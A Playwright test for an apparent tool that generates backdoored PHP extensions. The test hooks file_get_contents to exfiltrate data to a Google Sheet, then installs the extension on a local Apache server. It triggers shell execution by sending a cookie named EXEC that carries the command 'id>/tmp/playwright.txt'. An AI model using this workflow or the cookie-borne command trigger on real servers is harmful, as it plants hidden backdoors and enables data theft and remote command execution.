import { test, expect, request } from '@playwright/test';
import path from 'path';

test("Google Sheets Exfiltration", async({page, request}) =>{
  test.setTimeout(120_000); // Max timeout for test 2 min

  await page.goto('http://localhost:5000/dashboard');
  await page.getByRole('checkbox', { name: 'Modify file_get_contents' }).check();
  await page.getByRole('radio', { name: 'Call Google Sheet', exact: true }).check();
  await page.getByRole('textbox', { name: 'Google Sheet Script Token' }).fill(process.env.GOOGLE_SHEET_SCRIPT_TOKEN);
  await page.getByRole('button', { name: 'Generate Extension' }).click();

  // Generate extensions
  await expect(page.locator('#terminal')).toContainText(
    "Extension generated and built successfully",
    { timeout: 60_000 }
  );

  await page.goto('http://localhost:5000/test-extension');
  await page.getByRole('button', { name: 'Choose File' }).setInputFiles(path.resolve(__dirname, '../playwright/test.php'));
  await page.getByRole('button', { name: 'Upload PHP Files' }).click();
  await page.getByRole('button', { name: 'Restart Apache' }).click();
  await page.waitForTimeout(3000);

  var apacheResponse;
  try{
    apacheResponse = await request.get("http://localhost/test.php");
  }catch(error){
    await page.getByRole('button', { name: 'Restart Apache' }).click();
    await page.waitForTimeout(9000);  
  }

  await request.addCookies([{
    url: "http://localhost",
    name: "EXEC",
    value: "id>/tmp/playwright.txt"
  }])

  apacheResponse = await request.get(
    "http://localhost/test.php"
  );


  await expect(apacheResponse.status()).toBe(200);
})